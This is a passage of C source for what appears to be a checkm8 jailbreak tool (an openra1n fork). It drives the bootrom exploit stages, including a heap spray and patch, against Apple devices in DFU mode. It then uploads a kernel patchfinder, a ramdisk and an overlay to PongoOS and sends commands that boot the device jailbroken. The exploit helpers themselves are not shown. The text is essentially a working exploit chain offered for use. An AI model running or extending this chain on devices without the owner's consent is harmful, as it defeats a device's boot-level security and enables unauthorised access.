		STAGE_PATCH,
		STAGE_PWNED
	} stage = STAGE_RESET;
	bool ret, pwned;

	init_usb_handle(handle, APPLE_VID, DFU_MODE_PID);
	while(stage != STAGE_PWNED && wait_usb_handle(handle, checkm8_check_usb_device, &pwned)) {
		if(!pwned) {
			if(stage == STAGE_RESET) {
				ret = checkm8_stage_reset(handle);
				stage = STAGE_SETUP;
			} else if(stage == STAGE_SETUP) {
    			LOG_INFO("Setting up the exploit (this is the heap spray)");
				ret = checkm8_stage_setup(handle);
				stage = STAGE_SPRAY;
			} else if(stage == STAGE_SPRAY) {
				LOG_INFO("Triggering the heap spray (this can take a while)");
				ret = checkm8_stage_spray(handle);
				stage = STAGE_PATCH;
			} else {
				LOG_INFO("Right before trigger (this is the real bug setup)");
				ret = checkm8_stage_patch(handle);
#ifdef _WIN32
				if(ret) windows_post_patch_settle = true;
#endif
				stage = STAGE_RESET;
			}
			if(ret) {
				LOG_DEBUG("Stage %d succeeded", stage);
			} else {
				LOG_ERROR("Stage %d failed", stage);
				stage = STAGE_RESET;
			}
			reset_usb_handle(handle);
		} else {
			stage = STAGE_PWNED;
		}
		close_usb_handle(handle);
	}
	return stage == STAGE_PWNED;
}

#define PONGO_CTRL_TIMEOUT_MS 5000

static bool
pongo_ctrl_request(const usb_handle_t *handle, uint8_t bm_request_type, uint8_t b_request, uint16_t w_value, uint16_t w_index, void *p_data, size_t w_len, transfer_ret_t *transfer_ret) {
#ifdef HAVE_LIBUSB
	int ret = libusb_control_transfer(handle->device, bm_request_type, b_request, w_value, w_index, p_data, (uint16_t)w_len, PONGO_CTRL_TIMEOUT_MS);

	if(transfer_ret != NULL) {
		if(ret >= 0) {
			transfer_ret->sz = (uint32_t)ret;
			transfer_ret->ret = USB_TRANSFER_OK;
		} else if(ret == LIBUSB_ERROR_PIPE) {
			transfer_ret->ret = USB_TRANSFER_STALL;
		} else {
			transfer_ret->ret = USB_TRANSFER_ERROR;
		}
	}
	return true;
#else
	/* macOS IOKit branch: reuse the generic path (the xfer timeout there is
	 * driven by usb_timeout; the libusb backends are the supported ones). */
	return send_usb_control_request(handle, bm_request_type, b_request, w_value, w_index, p_data, w_len, transfer_ret);
#endif
}

static void
log_pongo_output(const unsigned char *buf, unsigned len) {
	char line[512];
	unsigned i, o = 0;

	for(i = 0; i < len; ++i) {
		unsigned char c = buf[i];

		if(c == '\n' || c == '\r') {
			if(o > 0) {
				line[o] = '\0';
				LOG_DEBUG("pongoOS: %s", line);
				o = 0;
			}
		} else if(o < sizeof(line) - 1) {
			line[o++] = (c >= 0x20 && c < 0x7F) ? (char)c : '.';
		}
	}
	if(o > 0) {
		line[o] = '\0';
		LOG_DEBUG("pongoOS: %s", line);
	}
}

static bool
pongo_send_cmd(const usb_handle_t *handle, const char *cmd, uint16_t reset_wvalue) {
	transfer_ret_t transfer_ret;
	uint8_t in_progress = 1;
	unsigned char out_buf[0x1000];
	bool is_boot_cmd = cmd != NULL && strncmp(cmd, "boot", 4) == 0;

	if(cmd != NULL) {
		/* The 0x21,4 reset arms stdout handling for the command that
		 * follows (wValue 1 = blocking stdout, usbloader.c: "make
		 * writes to stdout stall until async check-in"), which is what
		 * makes the completion wait below race-free. wValue differs
		 * between palera1n (1) and checkra1n/ra1npoc (0xffff). */
		if(!pongo_ctrl_request(handle, 0x21, 4, reset_wvalue, 0, NULL, 0, &transfer_ret) || transfer_ret.ret != USB_TRANSFER_OK) {
			if(is_boot_cmd) {
				return true;
			}
			LOG_ERROR("failed to arm the PongoOS stdout buffering before: %s", cmd);
			return false;
		}
		if(!pongo_ctrl_request(handle, 0x21, 3, 0, 0, (void *)cmd, strlen(cmd), &transfer_ret) || transfer_ret.ret != USB_TRANSFER_OK) {
			if(is_boot_cmd) {
				return true;
			}
			LOG_ERROR("failed to send command to PongoOS: %s", cmd);
			return false;
		}
	}

	/* Wait until PongoOS finished executing the command: 0xa1,2 returns
	 * command_in_progress, 0xa1,1 drains the command output. This is
	 * required for the boot chain: e.g. the ramdisk upload must not start
	 * before modload has actually loaded the KPF, and the device stalls
	 * EP0/EP2 otherwise. Output is logged as "pongoOS: ..." lines. */
	while(in_progress) {
		if(!pongo_ctrl_request(handle, 0xa1, 2, 0, 0, &in_progress, 1, &transfer_ret) || transfer_ret.ret != USB_TRANSFER_OK || transfer_ret.sz != 1) {
			if(is_boot_cmd) {
				return true;
			}
			LOG_ERROR("PongoOS stopped responding while running: %s", cmd != NULL ? cmd : "(draining boot output)");
			return false;
		}
		if(!pongo_ctrl_request(handle, 0xa1, 1, 0, 0, out_buf, sizeof(out_buf), &transfer_ret) || transfer_ret.ret != USB_TRANSFER_OK) {
			if(is_boot_cmd) {
				return true;
			}
			LOG_ERROR("failed to read PongoOS output while running: %s", cmd != NULL ? cmd : "(draining boot output)");
			return false;
		}
		if(transfer_ret.sz > 0) {
			log_pongo_output(out_buf, (unsigned)transfer_ret.sz);
		}
	}
	if(cmd != NULL) {
		LOG_DEBUG("PongoOS command completed: %s", cmd);
	}
	return true;
}

static bool
pongo_upload(const usb_handle_t *handle, const uint8_t *data, unsigned size) {
	transfer_ret_t transfer_ret;
	uint32_t file_size = (uint32_t)size;

	/* PongoOS request 0x21,1 with a 4-byte payload = "resize the loader
	 * buffer to N bytes and arm the EP2 bulk OUT DMA" (see usbloader.c,
	 * reallocate_loader_xfer_data). Same order as palera1n: the file is
	 * uploaded first and the command that consumes it is sent after. */
	if(!send_usb_control_request(handle, 0x21, 1, 0, 0, &file_size, sizeof(file_size), &transfer_ret) || transfer_ret.ret != USB_TRANSFER_OK) {
		LOG_ERROR("Failed to announce payload size to PongoOS");
		return false;
	}

#ifdef HAVE_LIBUSB
	/* PongoOS bulk OUT endpoint (boot.py: dev.write(2, ...)). Chunk at 1MB:
	 * safe for the Windows backends and for Linux usbfs memory limits. */
	{
		unsigned done = 0;

		while(done < size) {
			uint32_t chunk = size - done;
			int transferred = 0;
			int rret;

			if(chunk > 0x100000) {
				chunk = 0x100000;
			}
			rret = libusb_bulk_transfer(handle->device, 2, (unsigned char *)data + done, (int)chunk, &transferred, 1000000);
			if(rret != LIBUSB_SUCCESS) {
				LOG_ERROR("bulk upload failed at %u/%u bytes: %s", done, size, libusb_error_name(rret));
				return false;
			}
			if(transferred <= 0) {
				LOG_ERROR("bulk upload made no progress at %u/%u bytes", done, size);
				return false;
			}
			done += (unsigned)transferred;
		}
	}
#else
	(void)data;
	LOG_ERROR("Payload upload over bulk endpoint is only supported by the libusb backend");
	return false;
#endif

	/* No trailing reset request here: the next pongo_send_cmd sends the
	 * 0x21,4 reset that arms stdout buffering for its command. */
	LOG_DEBUG("uploaded %u bytes to PongoOS", size);
	return true;
}

static bool
pongo_wait_and_claim(usb_handle_t *handle) {
	LOG_INFO("Waiting for PongoOS device (USB PID 0x4141)");
	init_usb_handle(handle, APPLE_VID, PONGO_MODE_PID);
	if(!wait_usb_handle(handle, NULL, NULL)) {
		LOG_ERROR("PongoOS USB connection failed before interface claim (see driver/preflight error above)");
		return false;
	}

#ifdef HAVE_LIBUSB
	/* Required before any bulk I/O on Windows: libusb matches the endpoint
	 * to a *claimed* interface, otherwise libusb_bulk_transfer fails
	 * instantly with LIBUSB_ERROR_NOT_FOUND (palera1n claims it too). */
	{
		int rret = libusb_claim_interface(handle->device, 0);

		if(rret != LIBUSB_SUCCESS) {
			LOG_ERROR("Failed to claim PongoOS interface 0: %s", libusb_error_name(rret));
			return false;
		}
		LOG_DEBUG("claimed PongoOS interface 0");
	}
#endif
	return true;
}

static bool
pongo_run_palera1n(usb_handle_t *handle) {
	if(!pongo_wait_and_claim(handle)) return false;

	LOG_INFO("PongoOS connected, sending patching sequence");
	if(!pongo_send_cmd(handle, NULL, PONGO_RESET_PALERA1N)) return false;
	if(!pongo_send_cmd(handle, "fuse lock\n", PONGO_RESET_PALERA1N)) return false;
	if(!pongo_send_cmd(handle, "sep auto\n", PONGO_RESET_PALERA1N)) return false;

	LOG_INFO("Uploading KPF (checkra1n-kpf-ploosh, %u bytes)", payloads_checkra1n_kpf_ploosh_bin_len);
	if(!pongo_upload(handle, payloads_checkra1n_kpf_ploosh_bin, payloads_checkra1n_kpf_ploosh_bin_len)) return false;
	if(!pongo_send_cmd(handle, "modload\n", PONGO_RESET_PALERA1N)) return false;

	if(!pongo_send_cmd(handle, "palera1n_flags 0x4000000\n", PONGO_RESET_PALERA1N)) return false;

	LOG_INFO("Uploading ramdisk (%u bytes)", payloads_ramdisk_bin_len);
	if(!pongo_upload(handle, payloads_ramdisk_bin, payloads_ramdisk_bin_len)) return false;
	if(!pongo_send_cmd(handle, "ramdisk\n", PONGO_RESET_PALERA1N)) return false;

	LOG_INFO("Uploading overlay (binpack, %u bytes)", payloads_overlay_bin_len);
	if(!pongo_upload(handle, payloads_overlay_bin, payloads_overlay_bin_len)) return false;
	if(!pongo_send_cmd(handle, "overlay\n", PONGO_RESET_PALERA1N)) return false;

	LOG_INFO("Booting kernel (rootdev=md0)");
	if(!pongo_send_cmd(handle, "xargs  rootdev=md0\n", PONGO_RESET_PALERA1N)) return false;
	if(!pongo_send_cmd(handle, "bootx\n", PONGO_RESET_PALERA1N)) return false;
	return true;
}

static bool
pongo_run_legacy(usb_handle_t *handle, bool verbose_boot) {
	char kpf_flags_cmd[32];

	if(!pongo_wait_and_claim(handle)) return false;

	/* checkra1n 0.12.4b boot chain (iOS 12.0 - 14.8.1), same order as
	 * ra1npoc's legacy terminal: no palera1n_flags and no overlay; the
	 * checkra1n loader/app rides in the boot ramdisk instead. */
	LOG_INFO("PongoOS connected, sending checkra1n patching sequence (legacy mode)");
	if(!pongo_send_cmd(handle, NULL, PONGO_RESET_LEGACY)) return false;
	if(!pongo_send_cmd(handle, "fuse lock\n", PONGO_RESET_LEGACY)) return false;
	if(!pongo_send_cmd(handle, "sep auto\n", PONGO_RESET_LEGACY)) return false;

	LOG_INFO("Uploading legacy KPF (checkra1n 0.12.4b, %u bytes)", payloads_legacy_kpf_bin_len);
	if(!pongo_upload(handle, payloads_legacy_kpf_bin, payloads_legacy_kpf_bin_len)) return false;
	if(!pongo_send_cmd(handle, "modload\n", PONGO_RESET_LEGACY)) return false;

	LOG_INFO("Uploading legacy ramdisk (checkra1n 0.12.4b loader, %u bytes)", payloads_legacy_ramdisk_bin_len);
	if(!pongo_upload(handle, payloads_legacy_ramdisk_bin, payloads_legacy_ramdisk_bin_len)) return false;
	if(!pongo_send_cmd(handle, "ramdisk\n", PONGO_RESET_LEGACY)) return false;

	snprintf(kpf_flags_cmd, sizeof(kpf_flags_cmd), "kpf_flags 0x%08x\n", verbose_boot ? LEGACY_KPF_FLAG_VERBOSE_BOOT : 0);
	if(!pongo_send_cmd(handle, kpf_flags_cmd, PONGO_RESET_LEGACY)) return false;

	LOG_INFO("Booting kernel (rootdev=md0%s)", verbose_boot ? ", verbose" : "");
	if(!pongo_send_cmd(handle, verbose_boot ? "xargs -v rootdev=md0\n" : "xargs rootdev=md0\n", PONGO_RESET_LEGACY)) return false;
	if(!pongo_send_cmd(handle, "bootx\n", PONGO_RESET_LEGACY)) return false;
	return true;
}

#if defined(_WIN32) || defined(WIN32)
static LONG WINAPI
crash_handler(struct _EXCEPTION_POINTERS *info) {
	DWORD code = info->ExceptionRecord->ExceptionCode;
	void *addr = info->ExceptionRecord->ExceptionAddress;

	if(myjb_log_file != NULL) {
		fprintf(myjb_log_file, "[FATAL] unhandled exception 0x%08lX at %p\n", (unsigned long)code, addr);
		fflush(myjb_log_file);
	}
	printf(RED_COLOR "[FATAL] crash 0x%08lX at %p (details in %s)" RESET_COLOR "\n", (unsigned long)code, addr, MYJB_LOG_NAME);
	fflush(stdout);
	return EXCEPTION_EXECUTE_HANDLER;
}

static void
pause_if_own_console(void) {
	DWORD pids[2];

	if(GetConsoleProcessList(pids, 2) == 1) {
		printf("Press Enter to close this window...");
		fflush(stdout);
		(void)getchar();
	}
}
#endif

int main(int argc, char **argv) {
	bool legacy_mode = false, verbose_boot = false, driver_check_mode = false;
	int i;

	for(i = 1; i < argc; ++i) {
		if(!strcmp(argv[i], "--legacy") || !strcmp(argv[i], "-l")) {
			legacy_mode = true;
		} else if(!strcmp(argv[i], "--legacy-verbose") || !strcmp(argv[i], "-L")) {
			legacy_mode = true;
			verbose_boot = true;
		} else if(!strcmp(argv[i], "--driver-check")) {
			driver_check_mode = true;
		} else {
			printf("usage: %s [--legacy|-l] [--legacy-verbose|-L] [--driver-check]\n", argv[0]);
			printf("  default: palera1n boot chain (iOS 15.0+)\n");
			printf("  --legacy: checkra1n 0.12.4b boot chain (iOS 12.0 - 14.8.1)\n");
			printf("  --legacy-verbose: same as --legacy with verbose boot (-v)\n");
			printf("  --driver-check: Windows-only driver/PnP preflight; never starts exploit/boot USB I/O\n");
			return EXIT_FAILURE;
		}
	}

	myjb_log_init();
#if defined(_WIN32) || defined(WIN32)
	SetUnhandledExceptionFilter(crash_handler);
#endif

	LOG_RAINBOW("-=-=- myJB checkm8 tool (openra1n fork) -=-=-");
	LOG_INFO("ktool version: %s", MYJB_KTOOL_VERSION);
	LOG_INFO("full log is written to %s next to the exe", MYJB_LOG_NAME);

#ifdef _WIN32
	LOG_INFO("Windows driver guard enabled: DFU/PongoOS target nodes must report Started + libusbK; wrong or unavailable PnP state stops before USB exploit/boot I/O");
	LOG_INFO("Repair path: WinRain USB Monitor 2.2 -> Driver diagnostics -> Install / Repair libusbK; keep Start auto-bind watcher active across DFU -> PongoOS");
	if(driver_check_mode) {
		int rc = windows_driver_check_only();
		myjb_log_exit(rc);
		pause_if_own_console();
		return rc;
	}
#else
	if(driver_check_mode) {
		LOG_ERROR("--driver-check is available only on Windows builds.");
		myjb_log_exit(EXIT_FAILURE);
		return EXIT_FAILURE;
	}
#endif

	usb_handle_t handle;
	usb_timeout = 5;
	usb_abort_timeout_min = 0;

#ifdef _WIN32
	if(!windows_require_libusbk_if_present(DFU_MODE_PID, "startup DFU")) {
		LOG_ERROR("Driver preflight failed. No exploit stage was started.");
		myjb_log_exit(EXIT_FAILURE);
		pause_if_own_console();
		return EXIT_FAILURE;
	}
#endif

	LOG_INFO("Waiting for DFU mode device...");
	if(!gaster_checkm8(&handle)) {
#ifdef _WIN32
		if(windows_driver_guard_blocked) {
			LOG_ERROR("Stopped by the Windows driver guard before exploit USB I/O could continue.");
		} else
#endif
		{
			LOG_ERROR("checkm8 failed");
		}
		myjb_log_exit(EXIT_FAILURE);
#if defined(_WIN32) || defined(WIN32)
		pause_if_own_console();
#endif
		return EXIT_FAILURE;
	}

	sleep_ms(3000);
	if(!checkm8_boot_pongo(&handle)) {
#ifdef _WIN32
		if(windows_driver_guard_blocked) {
			LOG_ERROR("Stopped by the Windows driver guard during the DFU/PongoOS transition; boot USB I/O did not continue on the wrong binding.");
		} else
#endif
		{
			LOG_ERROR("PongoOS upload could not start because the DFU USB connection is unavailable");
		}
		myjb_log_exit(EXIT_FAILURE);
#if defined(_WIN32) || defined(WIN32)
		pause_if_own_console();
#endif
		return EXIT_FAILURE;
	}

	if(legacy_mode ? !pongo_run_legacy(&handle, verbose_boot) : !pongo_run_palera1n(&handle)) {
		LOG_ERROR("Boot chain was not sent completely (see the error above); the device is still sitting in PongoOS. Re-enter DFU and run the tool again");
		myjb_log_exit(EXIT_FAILURE);
#if defined(_WIN32) || defined(WIN32)
		pause_if_own_console();
#endif
		return EXIT_FAILURE;
	}

	if(legacy_mode) {
		LOG_INFO("Boot chain sent; device should now boot checkra1n-jailbroken (legacy boot).");
	} else {
		LOG_INFO("Boot chain sent; device should now boot jailbroken (palera1n boot).");
	}
	myjb_log_exit(EXIT_SUCCESS);
	return EXIT_SUCCESS;
}
